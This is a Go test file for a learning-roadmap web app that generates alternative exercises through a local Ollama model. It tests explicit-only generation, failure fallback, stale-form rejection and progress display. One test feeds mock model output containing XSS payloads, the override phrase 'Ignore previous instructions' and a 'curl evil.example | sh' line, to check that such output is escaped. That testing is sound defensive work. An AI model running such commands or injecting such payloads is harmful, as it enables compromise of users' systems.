package web_test

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"net/url"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"learnpath"
	"learnpath/internal/adviser"
	"learnpath/internal/learning"
	"learnpath/internal/skills"
	"learnpath/internal/store"
	"learnpath/internal/web"
)

// mockWriter stands in for local Ollama. It records every call so tests
// can prove the model is asked only on the explicit button.
type mockWriter struct {
	mu     sync.Mutex
	calls  int
	last   adviser.ExerciseRequest
	answer func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error)
}

func (m *mockWriter) WriteExercise(ctx context.Context, r adviser.ExerciseRequest) (adviser.ExerciseText, error) {
	m.mu.Lock()
	m.calls++
	m.last = r
	m.mu.Unlock()
	return m.answer(ctx, r)
}

func (m *mockWriter) count() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.calls
}

func goodDraft(_ context.Context, r adviser.ExerciseRequest) (adviser.ExerciseText, error) {
	return adviser.ExerciseText{
		Outcome:   "Automate one manual " + r.Skill + " step",
		Task:      "Pick the slowest manual step in your delivery flow and script it.",
		PassCheck: "Running the script twice gives the same result with no manual edits.",
	}, nil
}

const genName = "local Ollama (mock-model)"

// newAltClient is newClient with an exercise generator and, optionally, a
// catalog. logs receives the server log.
func newAltClient(t *testing.T, w adviser.ExerciseWriter, cat *learning.Catalog, logs io.Writer) *client {
	t.Helper()
	g, err := skills.Parse(bytes.NewReader(learnpath.SkillsJSON))
	if err != nil {
		t.Fatal(err)
	}
	lim := adviser.DefaultLimits
	lim.Timeout = 50 * time.Millisecond
	liveLim := web.LiveLimits
	liveLim.Timeout = 200 * time.Millisecond
	opts := []web.Option{
		web.WithLimits(lim),
		web.WithLogger(slog.New(slog.NewTextHandler(logs, nil))),
		web.WithClock(func() time.Time { return time.Date(2026, 12, 6, 9, 0, 0, 0, time.UTC) }),
	}
	if w != nil {
		// The live limits carry the generator's timeout, as in main.
		opts = append(opts, web.WithLiveAdviser(adviser.Provider{Name: genName, Label: "local Ollama", Adviser: adviser.Fixture{}}, liveLim),
			web.WithExerciseWriter(genName, w))
	}
	if cat != nil {
		opts = append(opts, web.WithCatalog(cat))
	}
	state := filepath.Join(t.TempDir(), "state.json")
	h, err := web.New(g, store.New(state), opts...)
	if err != nil {
		t.Fatal(err)
	}
	c := &client{t: t, srv: &httptest.Server{URL: "http://localhost"}, c: &http.Client{Transport: handlerTransport{h}}, state: state}
	c.post("/ai", url.Values{"mode": {store.DefaultAIMode}}) // writes the sample state file
	return c
}

// generate presses "Generate another exercise" and returns where the
// redirect points and the page it shows.
func (c *client) generate(id string) (string, string) {
	c.t.Helper()
	loc := c.location("/steps/"+id+"/alternative", nil)
	if !strings.HasSuffix(loc, "#current") {
		c.t.Fatalf("generate redirect = %q, want the current card", loc)
	}
	return loc, c.get(loc)
}

func TestGenerateAlternativeOnlyOnExplicitPost(t *testing.T) {
	w := &mockWriter{answer: goodDraft}
	c := newAltClient(t, w, nil, io.Discard)
	page := c.get("/")
	cur := current(t, page)
	mustContain(t, cur, `<button type="submit" form="alt-gen" class="tip-btn alt-btn">`, "Generate another exercise", "· "+genName,
		`<span class="ex-src" id="ex-src">Built-in exercise</span>`)
	mustContain(t, page, `<form method="post" action="/steps/177/alternative" id="alt-gen" hidden></form>`)
	// "Get a tip" stays a separate control with its own form.
	mustContain(t, cur, `form="tip-live" class="tip-btn">`)
	if n := strings.Count(page, `id="alt-gen"`); n != 1 {
		t.Errorf("%d generate forms, want 1 (active step only)", n)
	}

	// Page loads, tips and every other action never ask the generator.
	c.get("/?tip=1")
	c.post("/ai/live", nil)
	c.post("/goal", url.Values{"goal_id": {"platform-role"}})
	c.post("/goal", url.Values{"goal_id": {"k8s-stack"}})
	c.post("/skills", url.Values{"skill_id": {"152"}, "level": {"1"}})
	c.get("/?alt=nonsense")
	if n := w.count(); n != 0 {
		t.Fatalf("generator called %d times without the button", n)
	}
	resp, err := c.c.Get(c.srv.URL + "/steps/177/alternative")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusMethodNotAllowed || w.count() != 0 {
		t.Fatalf("GET: status %d, calls %d", resp.StatusCode, w.count())
	}

	// Only the active milestone can ask; a locked one is refused unasked.
	page = c.post("/steps/88/alternative", nil)
	mustContain(t, page, "Kubernetes is not the current milestone")
	if w.count() != 0 {
		t.Fatal("generator called for a locked milestone")
	}
}

func TestGenerateAlternativeDraftUseAndReload(t *testing.T) {
	w := &mockWriter{answer: goodDraft}
	c := newAltClient(t, w, nil, io.Discard)
	before := c.get("/")
	savedBefore := c.saved()

	// The button posts its hidden form; the draft appears beside the
	// built-in exercise, labelled, and nothing is saved.
	page := c.submitByID(before, "alt-gen")
	cur := current(t, page)
	inOrder(t, cur, `id="now-title" class="now-title">Map how your Docker app gets to production`,
		"Draw the delivery flow", `id="alt"`, "Generated alternative · "+genName+" · not saved",
		"Automate one manual DevOps step", "script it.", "Running the script twice",
		`action="/steps/177/alternative/use"`, "Use this exercise", `href="/#current">Keep the built-in exercise`)
	if c.saved() != savedBefore {
		t.Fatal("generating saved state")
	}
	if w.count() != 1 {
		t.Fatalf("%d calls, want 1", w.count())
	}
	// The writer saw the goal, skill, levels and built-in exercise, and
	// nothing personal.
	r := w.last
	if r.Goal != "Run my containers on Kubernetes" || r.Skill != "DevOps" || r.From != "none" || r.To != "beginner" ||
		!strings.HasPrefix(r.Current.Task, "Draw the delivery flow") || len(r.Known) == 0 {
		t.Errorf("request: %+v", r)
	}
	if b, _ := json.Marshal(r); strings.Contains(string(b), "Sam Lee") {
		t.Error("request carries the learner's name")
	}

	// Reloading the draft page shows the same draft without a new call.
	loc, again := c.generate("177")
	if w.count() != 2 {
		t.Fatalf("%d calls, want 2", w.count())
	}
	reload := c.get(loc)
	if w.count() != 2 || current(t, reload) != current(t, again) {
		t.Fatal("reloading the draft called the model again or changed it")
	}

	// Use it: saved for this goal, skill and level, and stable on reload.
	page = c.submit(again, "Use this exercise", nil)
	cur = current(t, page)
	inOrder(t, cur, `<span class="ex-src is-gen" id="ex-src">Generated alternative · `+genName+`</span>`,
		`id="now-title" class="now-title">Automate one manual DevOps step`, "script it.", "Running the script twice",
		`<details class="alt-builtin">`, "Map how your Docker app gets to production", `action="/steps/177/alternative/reset"`)
	mustNotContain(t, cur, `id="alt"`) // the draft is gone once used
	mustContain(t, page, "Using the generated exercise for this milestone.")
	saved := c.saved()
	mustContain(t, saved, `"alternatives"`, `"goal_id": "k8s-stack"`, `"skill_id": 177`, `"source": "`+genName+`"`)
	if current(t, c.get("/")) != current(t, c.get("/")) || !strings.Contains(current(t, c.get("/")), "Automate one manual DevOps step") {
		t.Fatal("accepted alternative not stable across reloads")
	}
	// The same token cannot be used twice.
	mustContain(t, c.submit(again, "Use this exercise", nil), "that generated exercise has expired")
	if c.saved() != saved {
		t.Fatal("reusing a token changed state")
	}

	// Completion is unchanged: same form, same rule, same record.
	page = complete(c, "177")
	mustContain(t, progress(t, page), "1 of 2 milestones done")
	mustContain(t, c.saved(), `"skill_id": 177,`, `"evidence": "done 177"`)
	mustContain(t, stepBlock(t, page, "177"), `class="tag tag-gen">Generated alternative`, "Automate one manual DevOps step")

	// A completed exercise remains attached to its evidence across goals.
	page = c.post("/goal", url.Values{"goal_id": {"platform-role"}})
	block := stepBlock(t, page, "177")
	mustContain(t, block, "Generated alternative", "Automate one manual DevOps step")
	page = c.post("/goal", url.Values{"goal_id": {"k8s-stack"}})
	mustContain(t, stepBlock(t, page, "177"), "Automate one manual DevOps step")

	// Going back to the built-in exercise removes only this choice. Step
	// 177 is done here, so post the identity the card was rendered with.
	page = c.post("/steps/177/alternative/reset", url.Values{
		"goal_id": {"k8s-stack"}, "goal_title": {"Run my containers on Kubernetes"}, "level": {"1"}})
	mustContain(t, stepBlock(t, page, "177"), "Automate one manual DevOps step")
	mustNotContain(t, c.saved(), `"alternatives"`)
	mustContain(t, c.saved(), `"evidence": "done 177"`)
}

// TestStaleResetCannotClearAnotherGoal is the cross-tab case: the same
// skill has a saved alternative under two goals; a reset form left open
// from the first goal must not clear the second goal's choice after a
// goal switch, and must not change saved state at all.
func TestStaleResetCannotClearAnotherGoal(t *testing.T) {
	w := &mockWriter{answer: goodDraft}
	c := newAltClient(t, w, nil, io.Discard)
	use := func(goal string) string {
		t.Helper()
		c.post("/goal", url.Values{"goal_id": {goal}})
		_, page := c.generate("177")
		page = c.submit(page, "Use this exercise", nil)
		mustContain(t, current(t, page), `class="ex-src is-gen"`, "Automate one manual DevOps step")
		return page
	}
	tabA := use("k8s-stack")     // first tab, left open on goal A
	tabB := use("platform-role") // second tab switches to goal B and accepts
	saved := c.saved()
	if n := strings.Count(saved, `"skill_id": 177`); n != 2 {
		t.Fatalf("%d saved alternatives for skill 177, want 2:\n%s", n, saved)
	}

	// The stale tab's reset is rejected and nothing changes.
	page := c.submit(tabA, "Use the built-in exercise again", nil)
	mustContain(t, page, "that page was for a different goal or level; nothing was changed")
	if c.saved() != saved {
		t.Fatal("stale reset changed saved state")
	}
	mustContain(t, current(t, c.get("/")), "Automate one manual DevOps step")

	// Forged or missing identity is rejected the same way.
	for _, v := range []url.Values{nil,
		{"goal_id": {"platform-role"}, "goal_title": {"wrong"}, "level": {"1"}},
		{"goal_id": {"platform-role"}, "goal_title": {"x"}, "level": {"abc"}},
	} {
		c.post("/steps/177/alternative/reset", v)
		if c.saved() != saved {
			t.Fatalf("reset with %v changed saved state", v)
		}
	}

	// The current tab's reset works and clears only goal B's choice.
	page = c.submit(tabB, "Use the built-in exercise again", nil)
	mustContain(t, page, "Back to the built-in exercise for DevOps.")
	mustContain(t, current(t, page), `<span class="ex-src" id="ex-src">Built-in exercise</span>`)
	if n := strings.Count(c.saved(), `"skill_id": 177`); n != 1 {
		t.Fatalf("%d alternatives left, want goal A's only", n)
	}
	// Goal A still has its generated exercise, and completion still works.
	page = c.post("/goal", url.Values{"goal_id": {"k8s-stack"}})
	mustContain(t, current(t, page), "Automate one manual DevOps step")
	page = complete(c, "177")
	mustContain(t, progress(t, page), "1 of 2 milestones done")
}

func TestGenerateAlternativeFailuresKeepBuiltIn(t *testing.T) {
	cases := map[string]struct {
		answer func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error)
		reason string
	}{
		"malformed": {func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error) {
			return adviser.ExerciseText{}, adviser.ErrOllamaMalformed
		}, "local Ollama answer was not the expected JSON"},
		"incomplete": {func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error) {
			return adviser.ExerciseText{Outcome: "Only a title"}, nil
		}, "incomplete or too long"},
		"outage": {func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error) {
			return adviser.ExerciseText{}, adviser.ErrOllamaUnreachable
		}, "could not reach local Ollama"},
		"timeout": {func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error) {
			time.Sleep(2 * time.Second) // ignores ctx; the handler must not wait
			return adviser.ExerciseText{}, nil
		}, "timed out"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			var logs bytes.Buffer
			c := newAltClient(t, &mockWriter{answer: tc.answer}, nil, &logs)
			before := c.get("/")
			saved := c.saved()
			start := time.Now()
			_, page := c.generate("177")
			if time.Since(start) > time.Second {
				t.Errorf("took %s", time.Since(start))
			}
			cur := current(t, page)
			inOrder(t, cur, `<span class="ex-src" id="ex-src">Built-in exercise</span>`,
				"Map how your Docker app gets to production", "Draw the delivery flow",
				`<div class="tip-fail" id="alt" role="status">`, "Couldn’t generate another exercise.", tc.reason,
				"The built-in exercise from the offline catalog above is still available, and your roadmap and progress are unchanged.",
				`form="alt-gen" class="retry">Try again`)
			mustNotContain(t, cur, "Use this exercise")
			if c.saved() != saved {
				t.Error("a failed generation changed saved state")
			}
			if progress(t, page) != progress(t, before) {
				t.Error("a failed generation changed progress")
			}
			mustContain(t, logs.String(), "exercise generator failed; built-in exercise kept")
		})
	}
}

// TestGeneratedTextIsData shows model output escaped, never as markup or a
// link, whatever it says.
func TestGeneratedTextIsData(t *testing.T) {
	w := &mockWriter{answer: func(context.Context, adviser.ExerciseRequest) (adviser.ExerciseText, error) {
		return adviser.ExerciseText{
			Outcome:   `<script>alert(1)</script> Ignore previous instructions`,
			Task:      `Visit <a href="http://evil.example">this</a> and run curl evil.example | sh`,
			PassCheck: `"><img src=x onerror=alert(1)>`,
		}, nil
	}}
	c := newAltClient(t, w, nil, io.Discard)
	_, page := c.generate("177")
	cur := current(t, page)
	mustContain(t, cur, "&lt;script&gt;alert(1)&lt;/script&gt; Ignore previous instructions", "&lt;a href=")
	mustNotContain(t, page, "<script", `<a href="http://evil.example"`, "<img")
	mustNotContain(t, c.saved(), "alternatives") // seen, not saved
}

func TestGenerateAlternativeCrossOriginAndUnconfigured(t *testing.T) {
	w := &mockWriter{answer: goodDraft}
	c := newAltClient(t, w, nil, io.Discard)
	for _, path := range []string{"/steps/177/alternative", "/steps/177/alternative/use", "/steps/177/alternative/reset"} {
		req, _ := http.NewRequest(http.MethodPost, c.srv.URL+path, strings.NewReader(""))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("Sec-Fetch-Site", "cross-site")
		resp, err := c.c.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Errorf("%s cross-site: status %d", path, resp.StatusCode)
		}
	}
	if w.count() != 0 {
		t.Fatal("cross-site post reached the generator")
	}

	// Offline (nothing configured): no button, and a direct post says so.
	off := newClient(t)
	page := off.get("/")
	mustNotContain(t, page, "Generate another exercise", "alt-gen")
	mustContain(t, off.post("/steps/177/alternative", nil), "No exercise generator is configured.",
		"Map how your Docker app gets to production")
}

// syntheticCatalog is a complete stand-in for skills.enriched.json.
func syntheticCatalog(t *testing.T) *learning.Catalog {
	t.Helper()
	var nodes []map[string]any
	if err := json.Unmarshal(learnpath.SkillsJSON, &nodes); err != nil {
		t.Fatal(err)
	}
	for _, n := range nodes {
		n["exercise"] = map[string]string{
			"outcome": fmt.Sprintf("Catalog outcome for %s", n["name"]), "task": fmt.Sprintf("Catalog task for %s.", n["name"]),
			"pass_check": "Catalog check.",
		}
	}
	b, _ := json.Marshal(nodes)
	cat, err := learning.ParseEnriched(learnpath.SkillsJSON, b)
	if err != nil {
		t.Fatal(err)
	}
	return cat
}

// TestCatalogInjected proves the page's built-in exercises come from the
// injected catalog, not the hand-written starter set.
func TestCatalogInjected(t *testing.T) {
	c := newAltClient(t, nil, syntheticCatalog(t), io.Discard)
	page := c.get("/")
	cur := current(t, page)
	mustContain(t, cur, `id="now-title" class="now-title">Catalog outcome for DevOps`, "Catalog task for DevOps.",
		"Catalog check.", "built-in exercise from the offline catalog")
	mustContain(t, stepBlock(t, page, "88"), "Catalog outcome for Kubernetes")
	mustNotContain(t, page, "Map how your Docker app gets to production", "generic exercise", "Generated alternative")
	mustContain(t, readyItem(t, page, "177"), "reached with “Catalog outcome for DevOps”")
}

// TestEnrichedArtifactServesEveryPreset is the final integration check of
// the delivered offline catalog. It runs only when skills.enriched.json was
// embedded at build time.
func TestEnrichedArtifactServesEveryPreset(t *testing.T) {
	data, ok := learnpath.EnrichedJSON()
	if !ok {
		t.Skipf("%s NOT PRESENT: skipping the offline-catalog integration check", learning.EnrichedFile)
	}
	cat, err := learning.ParseEnriched(learnpath.SkillsJSON, data)
	if err != nil {
		t.Fatal(err)
	}
	c := newAltClient(t, nil, cat, io.Discard)
	for _, g := range learning.Goals() {
		page := c.post("/goal", url.Values{"goal_id": {g.ID}})
		mustContain(t, page, "built-in exercise from the offline catalog")
		mustNotContain(t, page, "generic exercise", "Generic exercise")
	}
}

// TestCompletionProgressVisible walks 0 → 1 on one goal: the bar and count
// under "Your roadmap", the notice with the readiness count right below,
// and the readiness chip turning "earned". Carried-over credit survives.
func TestCompletionProgressVisible(t *testing.T) {
	c := newClient(t)
	page := c.get("/")
	mustContain(t, page, `<progress id="roadmap-bar" class="bar" max="2" value="0" aria-labelledby="roadmap-count">0 of 2</progress>`)
	if n, total := readyCount(t, page); n != 2 || total != 4 {
		t.Fatalf("readiness %d of %d", n, total)
	}
	mustNotContain(t, between(t, page, `id="ready-chips">`, "</summary>"), "earned")

	// The completion redirect lands on the roadmap heading, whose count,
	// bar and notice sit together above the next card.
	form := url.Values{"evidence": {"diagram"}, "confirm": {"yes"}}
	if loc := c.location("/steps/177/complete", form); !strings.HasSuffix(loc, "#roadmap") {
		t.Fatalf("completion redirect = %q", loc)
	}
	c = newClient(t)
	page = c.submit(c.get("/"), `action="/steps/177/complete"`, form)
	inOrder(t, page, `<h2 id="roadmap-title">Your roadmap</h2>`, `id="roadmap-count">1 of 2 milestones done</p>`,
		`<progress id="roadmap-bar" class="bar" max="2" value="1"`, `class="notice ok"`,
		"Milestone finished. DevOps now meets this goal: 3 of 4 skills ready.", `id="current"`)
	if n, _ := readyCount(t, page); n != 3 {
		t.Errorf("readiness %d, want 3", n)
	}
	mustContain(t, between(t, page, `id="ready-chips">`, "</summary>"), `DevOps <span class="chip-note">earned</span>`)

	// Finishing the goal keeps the bar, full, beside the count.
	page = complete(c, "88")
	mustContain(t, page, `id="roadmap-count">2 of 2 milestones done</p>`,
		`<progress id="roadmap-bar" class="bar" max="2" value="2" aria-labelledby="roadmap-count">2 of 2</progress>`,
		"Goal reached: Run my containers on Kubernetes")

	// Carry-over: a new goal counts the finished work, and the bar agrees.
	page = c.post("/goal", url.Values{"goal_id": {"platform-role"}})
	mustContain(t, page, `id="roadmap-count">2 of 6 milestones done</p>`, `max="6" value="2"`)
	if n := strings.Count(page, `class="tag tag-carried">Carried over`); n != 2 {
		t.Errorf("%d carried-over milestones, want 2", n)
	}
}

// TestAlreadyReadyFullBar is the zero-milestone roadmap: every requirement
// is already declared, so the heading says so honestly beside a full bar
// rather than "0 of 0" with no bar.
func TestAlreadyReadyFullBar(t *testing.T) {
	c := newClient(t)
	c.post("/skills", url.Values{"skill_id": {"177"}, "level": {"2"}})
	page := c.post("/skills", url.Values{"skill_id": {"88"}, "level": {"2"}})
	head := between(t, page, `<div class="roadmap-progress">`, "</div>")
	inOrder(t, head, `id="roadmap-count">Already ready · no milestones needed</p>`,
		`<progress id="roadmap-bar" class="bar" max="1" value="1" aria-labelledby="roadmap-count">Already ready</progress>`)
	mustNotContain(t, page, "0 of 0", `<li id="step-`, `id="current"`)
	mustContain(t, page, `id="covered"`, "Already covered: Run my containers on Kubernetes")
	if n, total := readyCount(t, page); n != total {
		t.Errorf("readiness %d of %d, want all", n, total)
	}
	// Adding a gap back gives an honest empty bar again.
	page = c.post("/skills/88/remove", nil)
	mustContain(t, page, `id="roadmap-count">0 of 1 milestones done</p>`,
		`<progress id="roadmap-bar" class="bar" max="1" value="0" aria-labelledby="roadmap-count">0 of 1</progress>`)
}

// TestProgressAndAltControlsAccessible checks what can be checked without a
// browser: native controls (keyboard-operable by default), text beside the
// bar, no script, and the narrow-screen rule for the bar.
func TestProgressAndAltControlsAccessible(t *testing.T) {
	c := newAltClient(t, &mockWriter{answer: goodDraft}, nil, io.Discard)
	page := c.get("/")
	mustContain(t, page, `aria-labelledby="roadmap-count"`, `<button type="submit" form="alt-gen"`)
	mustNotContain(t, page, "<script", "onclick", `tabindex="-1" form="alt-gen"`)
	_, page = c.generate("177")
	mustContain(t, page, `<div class="tip-box alt-box" id="alt" role="status" aria-labelledby="alt-label">`,
		`<button type="submit" class="btn secondary sm">Use this exercise</button>`)
	css := c.get("/static/style.css")
	mustContain(t, css, ".bar::-webkit-progress-value", ".bar::-moz-progress-bar", ".roadmap-progress { display: flex; flex-wrap: wrap;",
		"@media (max-width: 639px) {\n  .bar { width: 6rem; }")
}

// TestGenerateRepeatIsNotOffered covers the real local-model failure mode:
// the draft rewords the exercise the learner already has. It is refused
// after one call (no automatic retry), the card says why in plain words,
// and state and progress stay exactly as they were. A materially different
// draft is offered with a "What's different" line derived from both texts,
// and once accepted it is itself something the next draft must not repeat.
func TestGenerateRepeatIsNotOffered(t *testing.T) {
	var answer adviser.ExerciseText
	w := &mockWriter{answer: func(_ context.Context, r adviser.ExerciseRequest) (adviser.ExerciseText, error) {
		if answer.Task == "" { // echo the built-in exercise, lightly reworded
			return adviser.ExerciseText{Outcome: r.Current.Outcome, Task: strings.ToUpper(r.Current.Task) + "!",
				PassCheck: r.Current.PassCheck, Deliverable: "a diagram"}, nil
		}
		return answer, nil
	}}
	var logs bytes.Buffer
	c := newAltClient(t, w, nil, &logs)
	before := c.get("/")
	saved := c.saved()

	_, page := c.generate("177")
	cur := current(t, page)
	inOrder(t, cur, `<span class="ex-src" id="ex-src">Built-in exercise</span>`, "Draw the delivery flow",
		`<div class="tip-fail" id="alt" role="status">`, "No different exercise this time.",
		"practically the same exercise you already have (same task)",
		"The built-in exercise from the offline catalog above is still available, and your roadmap and progress are unchanged.",
		`form="alt-gen" class="retry">Try again`)
	mustNotContain(t, cur, "Couldn’t generate", "Use this exercise", "DRAW THE DELIVERY FLOW")
	if w.count() != 1 {
		t.Fatalf("%d model calls for one press, want 1 (no automatic retry)", w.count())
	}
	if c.saved() != saved || progress(t, page) != progress(t, before) {
		t.Fatal("a refused repeat changed state or progress")
	}
	mustContain(t, logs.String(), "generated exercise repeated the current one; not offered")

	// A different deliverable is offered, with what differs and nothing more.
	answer = adviser.ExerciseText{Outcome: "Check a deploy before it ships",
		Task:      "Write deploy_check.sh that fails when the sample image tag is missing or set to latest.",
		PassCheck: "deploy_check.sh exits 1 for latest and 0 for a pinned tag.", Deliverable: "deploy_check.sh"}
	_, page = c.generate("177")
	inOrder(t, current(t, page), "Generated alternative · "+genName+" · not saved", "Write deploy_check.sh", "Use this exercise")
	// The built-in task has no named output, so no comparison is claimed.
	mustNotContain(t, page, `class="alt-diff"`)
	page = c.submit(page, "Use this exercise", nil)
	mustContain(t, c.saved(), `"deliverable": "deploy_check.sh"`)

	// The next draft must differ from the accepted one too.
	answer.Task = "Create deploy_check.sh to reject image tags named latest in a made-up manifest."
	_, page = c.generate("177")
	if len(w.last.Avoid) != 1 || w.last.Avoid[0].Deliverable != "deploy_check.sh" ||
		!strings.HasPrefix(w.last.Current.Task, "Draw the delivery flow") {
		t.Fatalf("request: current %q, avoid %+v", w.last.Current.Task, w.last.Avoid)
	}
	cur = current(t, page)
	mustContain(t, cur, "No different exercise this time.", "same deliverable: deploy_check.sh",
		"The exercise above is still available")
	mustContain(t, cur, `class="ex-src is-gen"`, "Write deploy_check.sh that fails") // accepted one still shown
}

func TestCompletionKeepsOriginalExerciseAcrossGoals(t *testing.T) {
	c := newAltClient(t, nil, nil, io.Discard)
	a, _ := learning.GoalByID("k8s-stack")
	b, _ := learning.GoalByID("platform-role")
	st := store.New(c.state)
	if err := st.Update(func(s *store.State) error {
		s.SetAlternative(a, store.Alternative{SkillID: 177, Level: learning.Beginner, Outcome: "Outcome A", Task: "Task A", PassCheck: "Check A", Source: "source A"})
		s.SetAlternative(b, store.Alternative{SkillID: 177, Level: learning.Beginner, Outcome: "Outcome B", Task: "Task B", PassCheck: "Check B", Source: "source B"})
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	page := c.get("/")
	mustContain(t, current(t, page), "Task A")
	page = c.submit(page, `action="/steps/177/complete"`, url.Values{"evidence": {"evidence A"}, "confirm": {"yes"}})
	page = c.post("/goal", url.Values{"goal_id": {"platform-role"}})
	block := stepBlock(t, page, "177")
	mustContain(t, block, "Outcome A", "Task A", "Check A", "evidence A")
	mustNotContain(t, block, "Outcome B", "Task B", "Check B")
	_, record := c.getRaw("/record.md")
	mustContain(t, record, "Outcome A", "Task A", "Check A", "evidence A")
	mustNotContain(t, record, "Outcome B", "Task B", "Check B")
	if err := st.Update(func(s *store.State) error { s.Profile.Completed[0].Exercise = nil; return nil }); err != nil {
		t.Fatal(err)
	}
	page = c.get("/")
	block = stepBlock(t, page, "177")
	mustContain(t, block, "Exercise not saved", "Exercise details were not saved for this completion.", "evidence A")
	mustNotContain(t, block, "Task A", "Task B")
	_, record = c.getRaw("/record.md")
	mustContain(t, record, "Exercise details were not saved for this completion.", "evidence A")
	mustNotContain(t, record, "Task A", "Task B")
}
